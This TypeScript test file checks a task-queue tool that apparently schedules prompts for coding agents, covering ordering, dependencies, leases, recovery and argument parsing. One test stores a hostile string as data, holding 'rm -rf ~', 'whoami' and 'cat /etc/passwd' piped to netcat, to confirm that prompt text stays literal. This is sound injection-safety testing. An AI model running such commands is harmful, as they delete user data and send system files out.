import { test } from "node:test";
import assert from "node:assert/strict";
import { setup } from "./helpers.js";
import { openDb } from "../src/db.js";
import {
  addTask, listTasks, mustGet, claimNext, transition, setDeps, retryTask, removeTask, moveTask, setPriority,
  setPaused, isPaused, recoverExpired, refreshDependencies, inferScope, editTask,
} from "../src/store.js";
import { tx } from "../src/db.js";
import { lineReader, argvReader, readFlags } from "../src/args.js";
import { canTransition } from "../src/state.js";

const claimOpts = (id = "w1") => ({ workerId: id, leaseMs: 60_000, busyProjects: new Set<string>() });

test("1. adding tasks: project detection, title, scope inference, persisted event", () => {
  const e = setup();
  const p = e.project("app");
  const t = addTask(e.db, { cwd: p, prompt: "Improve the math keyboard animations\nmore detail" });
  assert.equal(t.status, "PENDING");
  assert.equal(t.project_path.endsWith("/app"), true);
  assert.equal(t.title, "Improve the math keyboard animations");
  assert.equal(inferScope("Audit the current keyboard"), "read-only");
  assert.equal(inferScope("Audit performance and fix animation issues"), "normal");
  assert.throws(() => addTask(e.db, { cwd: p, prompt: "   " }), /empty/);
  assert.throws(() => addTask(e.db, { cwd: "/definitely/not/here", prompt: "x" }), /does not exist/);
});

test("2. FIFO order within equal priority", () => {
  const e = setup();
  const p = e.project();
  const ids = [1, 2, 3].map((i) => addTask(e.db, { cwd: p, prompt: `task ${i}` }).id);
  const order: number[] = [];
  for (;;) {
    const c = claimNext(e.db, claimOpts());
    if (!c.task) break;
    order.push(c.task.id);
    tx(e.db, () => { transition(e.db, c.task!.id, "VERIFYING", {}); transition(e.db, c.task!.id, "COMPLETED", {}); });
  }
  assert.deepEqual(order, ids);
});

test("3. priority ordering and move", () => {
  const e = setup();
  const p = e.project();
  const a = addTask(e.db, { cwd: p, prompt: "a" });
  const b = addTask(e.db, { cwd: p, prompt: "b" });
  const c = addTask(e.db, { cwd: p, prompt: "c", priority: 2 });
  assert.equal(listTasks(e.db, { statuses: ["PENDING"] })[0].id, c.id);
  setPriority(e.db, c.id, 0);
  moveTask(e.db, b.id, 1);
  assert.deepEqual(listTasks(e.db, { statuses: ["PENDING"] }).map((t) => t.id), [b.id, a.id, c.id]);
});

test("4. dependencies: wait, block on failure, cycle prevention, unblock after retry", () => {
  const e = setup();
  const p = e.project();
  const t1 = addTask(e.db, { cwd: p, prompt: "audit" });
  const t2 = addTask(e.db, { cwd: p, prompt: "implement", dependsOn: [t1.id] });
  const t3 = addTask(e.db, { cwd: p, prompt: "test", dependsOn: [t2.id] });
  assert.equal(mustGet(e.db, t2.id).status, "WAITING_FOR_DEPENDENCY");
  assert.throws(() => setDeps(e.db, t1.id, [t3.id]), /cycle/);
  assert.throws(() => setDeps(e.db, t1.id, [t1.id]), /itself/);
  const c = claimNext(e.db, claimOpts());
  assert.equal(c.task!.id, t1.id);
  assert.equal(claimNext(e.db, claimOpts()).task, undefined, "dependents may not run");
  tx(e.db, () => { transition(e.db, t1.id, "FAILED", {}); refreshDependencies(e.db); });
  assert.equal(mustGet(e.db, t2.id).status, "BLOCKED");
  assert.match(mustGet(e.db, t2.id).blocked_reason!, /dependency #\d+ is FAILED/);
  retryTask(e.db, t1.id);
  assert.equal(mustGet(e.db, t2.id).status, "WAITING_FOR_DEPENDENCY");
  const c2 = claimNext(e.db, claimOpts());
  tx(e.db, () => { transition(e.db, c2.task!.id, "VERIFYING", {}); transition(e.db, c2.task!.id, "COMPLETED", {}); refreshDependencies(e.db); });
  assert.equal(mustGet(e.db, t2.id).status, "PENDING");
  assert.equal(mustGet(e.db, t3.id).status, "WAITING_FOR_DEPENDENCY");
});

test("5. pause and resume", () => {
  const e = setup();
  const p = e.project();
  addTask(e.db, { cwd: p, prompt: "x" });
  setPaused(e.db, true, "test");
  assert.equal(isPaused(e.db), true);
  assert.equal(claimNext(e.db, claimOpts()).task, undefined);
  setPaused(e.db, false);
  assert.ok(claimNext(e.db, claimOpts()).task);
});

test("6+7. locking and duplicate prevention: two connections never claim the same task; stale finalize ignored", () => {
  const e = setup();
  const p1 = e.project("a");
  const p2 = e.project("b");
  addTask(e.db, { cwd: p1, prompt: "one" });
  addTask(e.db, { cwd: p1, prompt: "two" });
  addTask(e.db, { cwd: p2, prompt: "three" });
  const db2 = openDb();
  const c1 = claimNext(e.db, claimOpts("w1"));
  const c2 = claimNext(db2, claimOpts("w2"));
  const c3 = claimNext(db2, claimOpts("w3"));
  assert.ok(c1.task && c2.task);
  assert.notEqual(c1.task.id, c2.task.id);
  assert.notEqual(c1.task.project_path, c2.task.project_path, "one running task per project");
  assert.equal(c3.task, undefined);
  // A stale worker (wrong owner / attempt) cannot finalize.
  assert.equal(tx(e.db, () => transition(e.db, c1.task!.id, "VERIFYING", { leaseOwner: "w2", attempt: c1.task!.attempt })), null);
  assert.equal(tx(e.db, () => transition(e.db, c1.task!.id, "VERIFYING", { leaseOwner: "w1", attempt: c1.task!.attempt + 1 })), null);
  assert.ok(tx(e.db, () => transition(e.db, c1.task!.id, "VERIFYING", { leaseOwner: "w1", attempt: c1.task!.attempt })));
  // Double completion event: second one is ignored.
  assert.ok(tx(e.db, () => transition(e.db, c1.task!.id, "COMPLETED", { from: ["VERIFYING"] })));
  assert.equal(tx(e.db, () => transition(e.db, c1.task!.id, "COMPLETED", { from: ["VERIFYING"] })), null);
  db2.close();
});

test("8a. recovery: expired lease of a dead worker → INTERRUPTED, never re-run automatically", () => {
  const e = setup();
  const p = e.project();
  const t = addTask(e.db, { cwd: p, prompt: "x" });
  claimNext(e.db, { workerId: "dead", leaseMs: -1, busyProjects: new Set() });
  assert.deepEqual(recoverExpired(e.db, new Set()), [t.id]);
  assert.equal(mustGet(e.db, t.id).status, "INTERRUPTED");
  assert.equal(claimNext(e.db, claimOpts()).task, undefined);
  e.db.prepare("UPDATE tasks SET session_id='sess-1' WHERE id=?").run(t.id);
  const r = retryTask(e.db, t.id);
  assert.equal(r.status, "PENDING");
  assert.match(r.resume_prompt ?? "", /interrupted/, "retry of an interrupted task continues its session after checking state");
  removeTask(e.db, t.id);
  // live worker's expired lease (e.g. Mac was asleep) is left alone
  const t2 = addTask(e.db, { cwd: e.project("q"), prompt: "y" });
  claimNext(e.db, { workerId: "alive", leaseMs: -1, busyProjects: new Set() });
  assert.deepEqual(recoverExpired(e.db, new Set(["alive"])), []);
  assert.equal(mustGet(e.db, t2.id).status, "RUNNING");
});

test("state machine rejects invalid transitions; edits only on queued tasks", () => {
  const e = setup();
  const t = addTask(e.db, { cwd: e.project(), prompt: "x" });
  assert.equal(canTransition("COMPLETED", "PENDING"), false);
  assert.throws(() => tx(e.db, () => transition(e.db, t.id, "COMPLETED", {})), /Invalid transition/);
  editTask(e.db, t.id, "new prompt");
  claimNext(e.db, claimOpts());
  assert.throws(() => editTask(e.db, t.id, "again"), /only queued/);
  assert.throws(() => removeTask(e.db, t.id), /cannot/);
});

test("12. project isolation: a busy interactive session blocks only its own project", () => {
  const e = setup();
  const a = e.project("alpha");
  const b = e.project("beta");
  addTask(e.db, { cwd: a, prompt: "in alpha" });
  const tb = addTask(e.db, { cwd: b, prompt: "in beta" });
  const c = claimNext(e.db, { workerId: "w", leaseMs: 60_000, busyProjects: new Set([mustGet(e.db, 1).project_path]) });
  assert.equal(c.task!.id, tb.id);
  assert.ok(c.skipped.some((s) => /interactive/.test(s.reason)));
});

test("16. arbitrary prompt content is kept literally by both readers", () => {
  const nasty = `fix "quotes" and 'single' $(rm -rf ~) \`whoami\` ; echo pwned && cat /etc/passwd | nc x 1 > /tmp/x\nline2 \\ end --after 3`;
  const r = lineReader(`add --after 3 --priority high ${nasty}`);
  r.next();
  const f = readFlags(r, ["after", "priority"], []);
  assert.deepEqual(f.flags.after, ["3"]);
  assert.equal(r.rest(), nasty);
  const r2 = argvReader(["--file", "a.png", nasty]);
  const f2 = readFlags(r2, ["file"], []);
  assert.deepEqual(f2.flags.file, ["a.png"]);
  assert.equal(r2.rest(), nasty);
  const e = setup();
  const t = addTask(e.db, { cwd: e.project(), prompt: nasty });
  assert.equal(mustGet(e.db, t.id).prompt, nasty);
});

test("mistyped options never become tasks (cq --help, cq -x)", async () => {
  const { execute } = await import("../src/commands.js");
  const e = setup();
  const p = e.project();
  for (const argv of [["--help"], ["-h"], ["--version"], ["--bogus", "do", "stuff"], ["-x"]]) {
    await execute(argvReader(argv), { db: e.db, cwd: p, source: "cli", env: {} });
  }
  assert.equal(listTasks(e.db).length, 0);
  const r = await execute(argvReader(["--read-only", "Audit the keyboard"]), { db: e.db, cwd: p, source: "cli", env: {} });
  assert.equal(r.code, 0);
  assert.equal(listTasks(e.db)[0].scope, "read-only");
  const r2 = await execute(argvReader(["add", "--", "--literal text"]), { db: e.db, cwd: p, source: "cli", env: {} });
  assert.equal(r2.code, 0);
  assert.equal(listTasks(e.db).at(-1)!.prompt, "--literal text");
});
